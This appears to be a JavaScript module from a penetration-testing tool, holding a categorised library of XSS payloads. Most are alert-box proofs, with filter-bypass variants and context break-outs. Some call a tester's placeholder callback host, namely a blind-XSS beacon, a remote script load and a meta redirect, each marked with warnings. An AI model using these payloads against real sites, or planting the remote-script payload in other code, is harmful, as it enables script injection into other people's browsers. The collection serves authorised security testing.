// XSS payloads. Proofs show a harmless alert or call back to the tester's own {CALLBACK_HOST};
// none of them collects cookies, tokens or form values.

const REPORTS_VISITORS = 'Runs for everyone who opens the page and sends its address to your callback, which can include tokens in the URL. Remove it as soon as you have your proof.'
const MOVES_VISITORS = 'Sends everyone who opens the page away from it. Use it only on a page no real user visits.'

const xssPayloads = {
  storedXSS: {
    name: 'Stored XSS Payloads',
    description: 'Saved by the application and run for everyone who opens the page',
    category: 'Stored XSS',
    payloads: [
      { name: 'Basic alert box', code: '<script>alert("XSS")</script>' },
      { name: 'Show the affected origin', code: '<script>alert(document.domain)</script>' },
      { name: 'Count cookies scripts can read', code: '<script>alert("Readable cookies: " + document.cookie.split(";").filter(c => c.trim()).length)</script>' },
      { name: 'Quiet proof in the console', code: '<script>console.log("rootbook-xss-probe", document.domain)</script>' },
      { name: 'Blind XSS callback', warning: REPORTS_VISITORS, code: '<script>new Image().src="https://{CALLBACK_HOST}/xss?page="+encodeURIComponent(location.origin+location.pathname)</script>' },
      { name: 'Load a script from your callback', warning: 'Runs whatever your callback serves, for everyone who opens the page. Serve a harmless script and remove the payload afterwards.', code: '<script src="https://{CALLBACK_HOST}/probe.js"></script>' }
    ]
  },
  reflectedXSS: {
    name: 'Reflected XSS Payloads',
    description: 'Returned straight away in the response to a request',
    category: 'Reflected XSS',
    payloads: [
      { name: 'Simple alert', code: '<script>alert("Reflected XSS")</script>' },
      { name: 'Script in a URL parameter', code: '?search=%3Cscript%3Ealert(%22XSS%22)%3C%2Fscript%3E' },
      { name: 'Image error in a URL parameter', code: '?search=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E' },
      { name: 'SVG in a URL parameter', code: '?search=%3Csvg%20onload%3Dalert(1)%3E' },
      { name: 'Break out of a quoted attribute', code: '?search=%22%3E%3Csvg%20onload%3Dalert(1)%3E' },
      { name: 'Base64 (only if the app decodes it)', code: '?msg=PHNjcmlwdD5hbGVydCgiWFNTIik8L3NjcmlwdD4=' }
    ]
  },
  eventHandlers: {
    name: 'Event Handler XSS',
    description: 'Runs from an HTML event, for places where script tags are removed',
    category: 'Event Handlers',
    payloads: [
      { name: 'Image onerror', code: '<img src=x onerror="alert(\'XSS\')">' },
      { name: 'Body onload', code: '<body onload="alert(\'XSS\')">' },
      { name: 'Input onfocus', code: '<input onfocus="alert(\'XSS\')" autofocus>' },
      { name: 'SVG onload', code: '<svg onload="alert(\'XSS\')">' },
      { name: 'iframe onload', code: '<iframe onload="alert(\'XSS\')"></iframe>' },
      { name: 'Details ontoggle', code: '<details open ontoggle="alert(\'XSS\')"><summary>x</summary></details>' },
      { name: 'Video source onerror', code: '<video><source onerror="alert(\'XSS\')" src="x"></video>' }
    ]
  },
  attributeInjection: {
    name: 'Attribute Injection XSS',
    description: 'For input that lands inside an HTML attribute',
    category: 'Attribute Injection',
    payloads: [
      { name: 'Close the tag', code: '"><img src=x onerror="alert(\'XSS\')">' },
      { name: 'Add an event, double quotes', code: '" autofocus onfocus="alert(\'XSS\')' },
      { name: 'Add an event, single quotes', code: "' autofocus onfocus='alert(1)" },
      { name: 'Script link (on click)', code: '<a href="javascript:alert(\'XSS\')">Click</a>' },
      { name: 'Button formaction (on click)', code: '<form><button formaction="javascript:alert(\'XSS\')">Send</button></form>' },
      { name: 'Meta refresh to your callback', warning: MOVES_VISITORS, code: '<meta http-equiv="refresh" content="0;url=https://{CALLBACK_HOST}/">' }
    ]
  },
  domBased: {
    name: 'DOM-based XSS',
    description: 'Values to feed a page script that writes input into the page unsafely',
    category: 'DOM-based XSS',
    payloads: [
      { name: 'Fragment written to innerHTML', code: '#<img src=x onerror=alert(1)>' },
      { name: 'Value written with document.write', code: '"><svg onload=alert(1)>' },
      { name: 'Value assigned to location or href', code: 'javascript:alert(document.domain)' },
      { name: 'Value inside a string passed to eval', code: "'-alert(1)-'" }
    ]
  },
  bypassTechniques: {
    name: 'WAF/Filter Bypass',
    description: 'Checks whether a filter matches text instead of encoding output',
    category: 'Bypass Techniques',
    payloads: [
      { name: 'Mixed case', code: '<ScRiPt>alert("XSS")</sCrIpT>' },
      { name: 'Slash instead of a space', code: '<svg/onload=alert(1)>' },
      { name: 'No parentheses', code: '<img src=x onerror=alert`1`>' },
      { name: 'HTML entities in an event', code: '<img src=x onerror="&#97;lert(1)">' },
      { name: 'Unicode escape in the function name', code: '<script>\\u0061lert(1)</script>' },
      { name: 'Hex escape in a string', code: '<img src=x onerror="eval(\'\\x61lert(1)\')">' },
      { name: 'Double URL encoding (only if decoded twice)', code: '%253Cscript%253Ealert(1)%253C%252Fscript%253E' }
    ]
  },
  svgBased: {
    name: 'SVG-based XSS',
    description: 'Runs through SVG, in a page or as an uploaded file',
    category: 'SVG Vectors',
    payloads: [
      { name: 'SVG script tag', code: '<svg><script>alert("XSS")</script></svg>' },
      { name: 'SVG animate', code: '<svg><animate onbegin="alert(\'XSS\')" attributeName="x" dur="1s" /></svg>' },
      { name: 'SVG foreignObject', code: '<svg><foreignObject><img src=x onerror="alert(\'XSS\')"></foreignObject></svg>' },
      { name: 'SVG link (on click)', code: '<svg><a href="javascript:alert(\'XSS\')"><text y="20">Click</text></a></svg>' },
      { name: 'SVG file to upload, opened directly', code: '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>' }
    ]
  },
  protocolHandlers: {
    name: 'Protocol Handler XSS',
    description: 'For input used as a link or frame address',
    category: 'Protocol Handlers',
    payloads: [
      { name: 'javascript: link (on click)', code: '<a href="javascript:alert(\'XSS\')">Click</a>' },
      { name: 'javascript: with a tab inside (on click)', code: '<a href="java&#9;script:alert(\'XSS\')">Click</a>' },
      { name: 'javascript: that looks like a URL', code: 'javascript://%0aalert(1)' },
      { name: 'javascript: frame', code: '<iframe src="javascript:alert(\'XSS\')"></iframe>' },
      { name: 'data: frame (runs, but cannot reach the page)', code: '<iframe src="data:text/html,<script>alert(\'XSS\')</script>"></iframe>' }
    ]
  },
  contextSpecific: {
    name: 'Context-Specific XSS',
    description: 'Breaks out of the exact place where the input lands',
    category: 'Context-Specific',
    payloads: [
      { name: 'Double-quoted JavaScript string', code: '"; alert("XSS"); //' },
      { name: 'Single-quoted JavaScript string', code: "'; alert('XSS'); //" },
      { name: 'JavaScript template literal', code: '${alert("XSS")}' },
      { name: 'Anywhere inside a script block, JSON included', code: '</script><script>alert("XSS")</script>' },
      { name: 'HTML attribute', code: '" autofocus onfocus="alert(\'XSS\')" x="' },
      { name: 'HTML comment', code: '--><img src=x onerror="alert(\'XSS\')">' },
      { name: 'Textarea', code: '</textarea><img src=x onerror="alert(\'XSS\')">' },
      { name: 'Style block', code: '</style><img src=x onerror="alert(\'XSS\')">' },
      { name: 'Link address', code: 'javascript:alert("XSS")' }
    ]
  }
}

export const testingPayloads = {
  detection: [
    '<script>alert("XSS")</script>',
    '"><script>alert("XSS")</script>',
    "'-alert('XSS')-'",
    '<img src=x onerror="alert(\'XSS\')">'
  ],
  basic: [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<iframe onload=alert(1)>'
  ]
}

export const getAllCategories = () => {
  const categories = new Set()
  Object.values(xssPayloads).forEach(payload => {
    categories.add(payload.category)
  })
  return Array.from(categories).sort()
}

export const getPayloadsByCategory = (category) => {
  return Object.entries(xssPayloads).filter(
    ([, payload]) => payload.category === category
  )
}
